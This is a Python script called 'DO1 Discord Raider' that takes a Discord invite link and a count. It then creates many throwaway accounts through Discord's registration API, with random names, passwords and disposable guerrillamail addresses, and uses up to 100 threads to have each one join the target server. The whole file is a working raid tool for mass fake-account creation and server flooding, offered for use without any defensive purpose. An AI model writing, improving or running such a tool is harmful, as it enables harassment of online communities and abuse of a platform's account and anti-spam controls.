#!/usr/bin/env python3
import requests
import json
import threading
import time
import random
import string
import sys
import os
import re
from colorama import Fore, Style, init
init(autoreset=True)

R=Fore.RED;G=Fore.GREEN;Y=Fore.YELLOW;C=Fore.CYAN;W=Fore.WHITE;M=Fore.MAGENTA
os.system('cls' if os.name == 'nt' else 'clear')

print(f"""
{R}   ██████╗  ██████╗ ██╗
{R}   ██╔══██╗██╔═══██╗██║
{R}   ██║  ██║██║   ██║██║
{R}   ██║  ██║██║   ██║██║
{R}   ██████╔╝╚██████╔╝███████╗
{R}   ╚═════╝  ╚═════╝ ╚══════╝
{R}   ██████╗ ██╗███████╗ ██████╗ ██████╗ ██████╗ 
{R}   ██╔══██╗██║██╔════╝██╔════╝██╔═══██╗██╔══██╗
{R}   ██║  ██║██║███████╗██║     ██║   ██║██████╔╝
{R}   ██║  ██║██║╚════██║██║     ██║   ██║██╔══██╗
{R}   ██████╔╝██║███████║╚██████╗╚██████╔╝██║  ██║
{R}   ╚═════╝ ╚═╝╚══════╝ ╚═════╝ ╚═════╝ ╚═╝  ╚═╝
{R}█████████████████████████████████████████████████
{R}███  {W}DO1 DISCORD RAIDER {R}███  {Y}REAL ACCOUNTS {R}███
{R}███  {C}901 {R}███  {M}MASS JOIN • FAST • POWERFUL {R}███
{R}█████████████████████████████████████████████████
""")

# ========================================
# INPUT
# ========================================
INVITE_LINK = input(f"{G}ENTER FULL INVITE LINK (e.g., https://discord.gg/abc123): {W}").strip()
COUNT = int(input(f"{G}NUMBER OF ACCOUNTS TO JOIN: {W}").strip())

# ===== EXTRACT INVITE CODE =====
match = re.search(r'discord(?:app)?\.(?:com|gg)/([a-zA-Z0-9\-_]+)', INVITE_LINK)
if not match:
    print(f"{R}ERROR: Invalid Discord invite link")
    sys.exit(1)
INVITE_CODE = match.group(1)

print(f"{G}[+] Extracted invite code: {INVITE_CODE}")

# ========================================
# GENERATE ACCOUNT DATA
# ========================================
def random_username(index):
    return f"User_{index}_{random.randint(1000,9999)}"

def random_email():
    return ''.join(random.choices(string.ascii_lowercase, k=8)) + str(random.randint(100,999)) + "@guerrillamail.com"

def random_password():
    return ''.join(random.choices(string.ascii_letters + string.digits, k=12))

# ========================================
# DISCORD ACCOUNT CREATOR + JOIN
# ========================================
def create_and_join(index):
    email = random_email()
    username = random_username(index)
    password = random_password()
    
    register_payload = {
        "email": email,
        "username": username,
        "password": password,
        "invite": INVITE_CODE,
        "consent": True,
        "date_of_birth": "2000-01-01"
    }
    
    try:
        r = requests.post("https://discord.com/api/v9/auth/register", json=register_payload, timeout=5)
        if r.status_code in [200, 201]:
            data = r.json()
            token = data.get("token")
            if token:
                headers = {"Authorization": token, "Content-Type": "application/json"}
                join = requests.post(f"https://discord.com/api/v9/invites/{INVITE_CODE}", headers=headers, timeout=5)
                if join.status_code in [200, 201, 204]:
                    return True
    except:
        pass
    return False

# ========================================
# MAIN RAIDER ENGINE
# ========================================
joined = 0
lock = threading.Lock()
stop = threading.Event()
MAX_THREADS = 100

def worker(index):
    global joined
    if stop.is_set():
        return
    if create_and_join(index):
        with lock:
            joined += 1
            print(f"{G}[+] #{joined} | Account {index} joined successfully")
    else:
        # Retry once
        if create_and_join(index):
            with lock:
                joined += 1
                print(f"{G}[+] #{joined} | Account {index} joined (retry)")

# ========================================
# LAUNCH
# ========================================
print(f"{R}[+] STARTING DISCORD RAID...")
print(f"{Y}[*] TARGET: {INVITE_LINK}")
print(f"{Y}[*] INVITE CODE: {INVITE_CODE}")
print(f"{Y}[*] ACCOUNTS: {COUNT}")
print(f"{Y}[*] THREADS: {MAX_THREADS} (MAX SPEED)\n")

start_time = time.time()

threads = []
for i in range(1, COUNT + 1):
    t = threading.Thread(target=worker, args=(i,))
    t.daemon = True
    t.start()
    threads.append(t)
    if i % MAX_THREADS == 0:
        time.sleep(0.05)

for t in threads:
    t.join(timeout=0.1)

end_time = time.time()
elapsed = end_time - start_time

# ========================================
# RESULT
# ========================================
print(f"""
{R}╔══════════════════════════════════════════════════════════════╗
{R}║                     {C}RAID COMPLETE {R}║
{R}╠══════════════════════════════════════════════════════════════╣
{R}║  {Y}TARGET LINK         {C}► {INVITE_LINK}
{R}║  {Y}INVITE CODE         {C}► {INVITE_CODE}
{R}║  {Y}ACCOUNTS JOINED     {C}► {joined}
{R}║  {Y}TIME ELAPSED        {C}► {elapsed:.2f} SECONDS
{R}║  {Y}SPEED               {C}► {int(joined / elapsed if elapsed > 0 else 0)} ACCOUNTS/SEC
{R}╚══════════════════════════════════════════════════════════════╝
""")

print(f"{R}██████████████████████████████████████████████████████████")
print(f"{R}███   {C}DO1 {R}███   {Y}901 INSERTED {joined} ACCOUNTS {R}███")
print(f"{R}██████████████████████████████████████████████████████████")
print(f"{M}😈")